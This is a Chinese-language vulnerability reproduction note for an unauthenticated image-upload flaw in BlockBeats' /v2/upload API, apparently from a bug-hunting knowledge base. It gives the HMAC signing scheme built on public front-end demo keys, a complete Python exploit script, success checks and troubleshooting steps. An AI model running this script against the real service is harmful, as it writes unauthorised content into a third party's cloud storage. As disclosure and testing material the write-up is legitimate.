# BlockBeats POST /v2/upload 未鉴权任意图片上传

## 结论
上传接口只校验「前端公开 demo App-Key 的 HMAC 签名」，不校验用户 token。任何人可匿名把图片写进品牌阿里云 OSS（image.blockbeats.cn）并得到公开 URL。

## 前置
- api.blockbeats.cn 直连可达（有系统代理必须 --noproxy '*' / trust_env=False）
- 一枚宽高 ≥ 100px 的真实 JPEG（服务端会解码校验；1x1 报 `图片最小宽度不能小于100px`，.svg 报类型不支持）
- 零账号 / 零 Cookie / 零 token

## 签名算法
```
ts      = 毫秒时间戳（字符串）
nonce   = 16 字符随机串
msg     = "POST|/v2/upload|<ts>|<nonce>|"      # 末尾 bodyhash 段留空即通过
sig     = HMAC_SHA256(app_secret, msg) 的小写 hex
headers = X-App-Key / X-Timestamp / X-Nonce / X-Signature
```
app_key / app_secret 取自 www.theblockbeats.info 的 Nuxt chunk（公开 demo 凭据）。

## 复现脚本
```python
#!/usr/bin/env python3
# 用法: python3 blockbeats_v2_upload_unauth.py <宽高>=100px 的 jpg>
import hashlib, hmac, secrets, sys, time, requests

BASE = "https://api.blockbeats.cn"
PATH = "/v2/upload"
APP_KEY = "<前端 bundle 中公开的 demo appKey>"
APP_SECRET = "<前端 bundle 中公开的 demo appSecret>"

img = sys.argv[1]
ts = str(int(time.time() * 1000))
nonce = secrets.token_hex(8)      # 16 字符
body_hash = ""                    # multipart 无法预计算；该路由不校验
msg = f"POST|{PATH}|{ts}|{nonce}|{body_hash}"
sig = hmac.new(APP_SECRET.encode(), msg.encode(), hashlib.sha256).hexdigest()

s = requests.Session()
s.trust_env = False               # 必须直连
with open(img, "rb") as f:
    r = s.post(BASE + PATH,
        headers={"X-App-Key": APP_KEY, "X-Timestamp": ts, "X-Nonce": nonce,
                 "X-Signature": sig, "User-Agent": "Mozilla/5.0"},
        files={"file": (img.split("/")[-1], f.read(), "image/jpeg")}, timeout=30)
print(r.status_code, r.text)
```

## 判据
1. 上传 → `HTTP 200` + `{"code":0,"msg":"上传成功","data":{"url":"https://image.blockbeats.cn/file_v6/<日期>/<hash>.jpg"}}`
2. 回读：`curl -D- "<url>"` → `200`，`Server: AliyunOSS`，`Content-Type: image/jpeg`（无任何鉴权）

## 失败排查
- 签名串方法必须大写 POST、path 只含 `/v2/upload`（带 query 会失败）
- ts 与服务器时间偏差过大 → 签名不通过
- 图片非真实可解码 JPEG / 宽度 < 100px / 后缀白名单外（svg、html 不支持）
- 走代理得到非预期 200：用 `--noproxy '*'` 或 `trust_env=False` 重测

## 利用上限
OSS 静态托管 + 图片类型/尺寸白名单 ⇒ 不能执行脚本、不能改站。价值是「品牌 CDN 上的匿名图床」（内容栽赃、配额消耗），severity=low。

## 关联
同目标签名方案与 token 鉴权边界见知识库 `blockbeats-前端-api-签名方案可从-bundle-复现-appkey-secret-硬编码-token`。